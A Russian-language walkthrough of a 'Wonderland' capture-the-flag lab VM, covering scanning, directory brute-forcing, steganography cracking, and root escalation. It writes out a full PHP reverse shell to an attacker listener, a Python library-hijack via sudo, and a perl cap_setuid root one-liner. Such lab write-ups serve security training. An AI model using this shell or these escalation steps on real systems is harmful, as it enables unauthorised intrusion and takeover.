Цель - найти флаг, получить права доступа пользователя root(сложность: Hard)

Решение:

1.Находим IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.22

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -p- -v 10.0.2.22 -oN W0nd3rl4ndCTF_nmap
```

```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-07 10:26 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.00s elapsed
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.00s elapsed
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.00s elapsed
  Initiating ARP Ping Scan at 10:26
  Scanning 10.0.2.22 [1 port]
  Completed ARP Ping Scan at 10:26, 0.03s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 10:26
  Completed Parallel DNS resolution of 1 host. at 10:26, 2.05s elapsed
  Initiating SYN Stealth Scan at 10:26
  Scanning 10.0.2.22 [65535 ports]
  Discovered open port 22/tcp on 10.0.2.22
  Discovered open port 1111/tcp on 10.0.2.22
  Completed SYN Stealth Scan at 10:26, 4.00s elapsed (65535 total ports)
  Initiating Service scan at 10:26
  Scanning 2 services on 10.0.2.22
  Completed Service scan at 10:26, 11.17s elapsed (2 services on 1 host)
  NSE: Script scanning 10.0.2.22.
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.43s elapsed
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.01s elapsed
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.00s elapsed
  Nmap scan report for 10.0.2.22
  Host is up (0.00026s latency).
  Not shown: 65533 closed tcp ports (reset)
  PORT     STATE SERVICE VERSION
  22/tcp   open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   1024 9b:5a:9f:01:0e:7d:f5:26:64:be:d2:dd:a3:68:87:f6 (DSA)
  |   2048 8d:bb:cf:3f:9e:75:6c:5f:8b:54:dd:6b:a6:33:89:f9 (RSA)
  |   256 2f:4b:e7:fe:d4:95:29:55:0b:34:cb:17:b2:ea:fa:cf (ECDSA)
  |_  256 b8:a0:9c:38:c4:b5:a6:79:70:94:28:2b:b9:96:ff:69 (ED25519)
  1111/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
  |_http-server-header: Apache/2.4.7 (Ubuntu)
  |_http-title: Wonderland
  | http-methods: 
  |_  Supported Methods: POST OPTIONS GET HEAD
  MAC Address: 08:00:27:5B:D3:60 (Oracle VirtualBox virtual NIC)
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.00s elapsed
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.00s elapsed
  Initiating NSE at 10:26
  Completed NSE at 10:26, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 18.14 seconds
             Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.http://10.0.2.22:1111/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/d771c493-2c5b-4cc6-be39-78ca78dd2c39" />

4.Проведём брутфорс директорий:
```bash
  feroxbuster -u http://10.0.2.22:1111/
                                                                                                                                                                                               
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.22:1111/
   🚩  In-Scope Url          │ 10.0.2.22
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET       10l       30w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       75l      242w     2385c http://10.0.2.22:1111/
  301      GET        9l       28w      308c http://10.0.2.22:1111/a => http://10.0.2.22:1111/a/
  301      GET        9l       28w      308c http://10.0.2.22:1111/r => http://10.0.2.22:1111/r/
  404      GET        9l       33w      288c http://10.0.2.22:1111/external%20files
  404      GET        9l       33w      287c http://10.0.2.22:1111/Style%20Library
  404      GET        9l       33w      284c http://10.0.2.22:1111/modern%20mom
  404      GET        9l       33w      288c http://10.0.2.22:1111/Web%20References
  301      GET        9l       28w      310c http://10.0.2.22:1111/r/a => http://10.0.2.22:1111/r/a/
  404      GET        9l       33w      286c http://10.0.2.22:1111/a/modern%20mom
  404      GET        9l       33w      284c http://10.0.2.22:1111/Contact%20Us
  404      GET        9l       33w      290c http://10.0.2.22:1111/a/Web%20References
  404      GET        9l       33w      285c http://10.0.2.22:1111/Donate%20Cash
  404      GET        9l       33w      283c http://10.0.2.22:1111/Home%20Page
  404      GET        9l       33w      288c http://10.0.2.22:1111/Press%20Releases
  404      GET        9l       33w      286c http://10.0.2.22:1111/a/Contact%20Us
  404      GET        9l       33w      286c http://10.0.2.22:1111/Bequest%20Gift
  404      GET        9l       33w      283c http://10.0.2.22:1111/Gift%20Form
  404      GET        9l       33w      284c http://10.0.2.22:1111/New%20Folder
  404      GET        9l       33w      285c http://10.0.2.22:1111/Site%20Assets
  404      GET        9l       33w      287c http://10.0.2.22:1111/a/Donate%20Cash
  404      GET        9l       33w      285c http://10.0.2.22:1111/a/Home%20Page
  404      GET        9l       33w      290c http://10.0.2.22:1111/a/Press%20Releases
  404      GET        9l       33w      285c http://10.0.2.22:1111/r/Home%20Page
  404      GET        9l       33w      290c http://10.0.2.22:1111/r/Press%20Releases
  404      GET        9l       33w      290c http://10.0.2.22:1111/r/Privacy%20Policy
  404      GET        9l       33w      288c http://10.0.2.22:1111/a/Bequest%20Gift
  404      GET        9l       33w      285c http://10.0.2.22:1111/a/Gift%20Form
  404      GET        9l       33w      286c http://10.0.2.22:1111/a/New%20Folder
  404      GET        9l       33w      287c http://10.0.2.22:1111/a/Site%20Assets
  404      GET        9l       34w      292c http://10.0.2.22:1111/r/Life%20Income%20Gift
  [####################] - 29s    90011/90011   0s      found:30      errors:5      
  [####################] - 23s    30000/30000   1286/s  http://10.0.2.22:1111/ 
  [####################] - 27s    30000/30000   1103/s  http://10.0.2.22:1111/a/ 
  [####################] - 28s    30000/30000   1081/s  http://10.0.2.22:1111/r/ 
  [####################] - 4s     30000/30000   8564/s  http://10.0.2.22:1111/r/a/ => Directory listing (add --scan-dir-listings to scan)
  [####################] - 4s     30000/30000   6954/s  http://10.0.2.22:1111/r/a/b/ => Directory listing (add --scan-dir-listings to scan)
```
Логически можно догадаться, что скорее всего путь будет выглядеть как rabbit, и перейдя по http://10.0.2.22:1111/r/a/b/ находим продолжения директорий где и получаем:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/094c2d9b-0621-465b-998e-482ea348f336" />
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/0fd7cdca-538a-44e0-9e56-33d5dcee99a3" />
находим подсказку - /0p3n-th3-d00r/. Это, скорее всего продолжение директории:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/50e06d45-6706-4593-8cfd-e8d67baa2c3c" />
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/93db6596-8007-4e4f-a247-3e4acaeecf42" />
Замечаем зашифрованные текста. Попробуем найти тип шифрования и расшифровать главный текст, а потом этим же способом - расшифровать подсказку:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/334cf72f-ef19-4a04-807d-11b1a700e2cd" />
Это директория - картинка:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/d82f1f9c-c290-4c23-962b-dda1c671a5fa" />
Скачав её, мы пробуем применить ```bash stegseek 0p3nth3d00r.jpg /usr/share/wordlists/rockyou.txt``` для попытки расшифровки чего-либо из картинки:
```bash
  stegseek 0p3nth3d00r.jpg /usr/share/wordlists/rockyou.txt 
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: ""
[i] Original filename: "text.txt".
[i] Extracting to "0p3nth3d00r.jpg.out".

cat 0p3nth3d00r.jpg.out
/7538ebc37ad0917853e044b9b42bd8a4
```
Мы нашли ещё одно продолжение директорий:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/fdef7db3-8af8-4e01-993a-bfbd09ff2c94" />
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/fb6f2d7a-77b8-463f-8c1e-5476da98bf06" />
Сюда, скорее всего, мы сможем загрузить наш shell.php:
```php
  <?php
  // Reverse shell to 10.0.2.15:9001
  set_time_limit(0);
  $ip = '10.0.2.15';
  $port = 9001;
  
  $sock = fsockopen($ip, $port);
  if (!$sock) {
      die("Connection failed");
  }
  
  $descriptorspec = array(
      0 => $sock,
      1 => $sock,
      2 => $sock
  );
  
  $process = proc_open('/bin/sh', $descriptorspec, $pipes);
  if (!is_resource($process)) {
      die("Shell failed");
  }
  
  proc_close($process);
  ?>
```
Загружаем его, запускаем на атакующей машине nc -lvnp 9001:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/103a22b4-dba2-4dd6-8cae-5604523e9258" />
И вот отсюда его запускаем и ловим наш shell. Смотрим доступные нам команды. Замечаем исполняемый на python скрипт poem.py от которого мы сможем использовать наш созданный random.py:
```bash
  nc -lvnp 9001           
  listening on [any] 9001 ...
  connect to [10.0.2.15] from (UNKNOWN) [10.0.2.22] 50168
  ls
  shell.php
  pwd
  /var/www/html/r/a/b/b/i/t/0p3n-th3-d00r/7538ebc37ad0917853e044b9b42bd8a4/uploads
  sudo -l
  Matching Defaults entries for www-data on w0nd3rl4nd:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User www-data may run the following commands on w0nd3rl4nd:
      (rabbit) NOPASSWD: /usr/bin/python3 /var/www/html/poem.py
  ls -la /var/www/html/poem.py
  -rw-r--r-- 1 root root 138 Aug 13  2024 /var/www/html/poem.py
  cat /var/www/html/poem.py
  import random
  
  def roll_dice():
      return random.randint(1, 6)
  
  # Roll the dice and print the result
  print("You rolled a", roll_dice())
```
Для удобства сделаем TTY видимость ```bash python3 -c 'import pty; pty.spawn("/bin/bash")'```
После этого переходим туда где мы нашли нужные папки, создаём специальный скрипт и запускаем от пользователя rabbit:
```bash
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  <th3-d00r/7538ebc37ad0917853e044b9b42bd8a4/uploads$ cd /var/www/html
  cd /var/www/html
  www-data@w0nd3rl4nd:/var/www/html$touch random.py
  touch random.py
  www-data@w0nd3rl4nd:/var/www/html$ echo "import os" > random.py
  echo "import os" > random.py
  www-data@w0nd3rl4nd:/var/www/html$ echo "os.system('/bin/bash')" >> random.py
  echo "os.system('/bin/bash')" >> random.py
  www-data@w0nd3rl4nd:/var/www/html$ sudo -u rabbit /usr/bin/python3 /var/www/html/poem.py
  <w/html$ sudo -u rabbit /usr/bin/python3 /var/www/html/poem.py               
  rabbit@w0nd3rl4nd:/var/www/html$ id
  id
  uid=1002(rabbit) gid=1002(rabbit) groups=1002(rabbit),1001(alice)
```
И вот мы стали rabbit пользователем

5.!Как и SUID, есть путь определения исполняемых файлов, такой как анализ CAPABILITIES. Проверим это:
```bash
  rabbit@w0nd3rl4nd:/var/www/html$ getcap -r / 2>/dev/null
  getcap -r / 2>/dev/null
  /usr/bin/perl = cap_setuid+ep
  /usr/bin/perl5.18.2 = cap_setuid+ep
```

6.С помощью интернета и ии - определяем как можно, с помощью данной информации, повысить привилегии:
```bash
  rabbit@w0nd3rl4nd:/var/www/html$/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
```
<img width="753" height="591" alt="flag_hard" src="https://github.com/user-attachments/assets/da00121f-3870-4164-b11e-20797214cc0b" />

Вот, и стали root, и получили флаг)
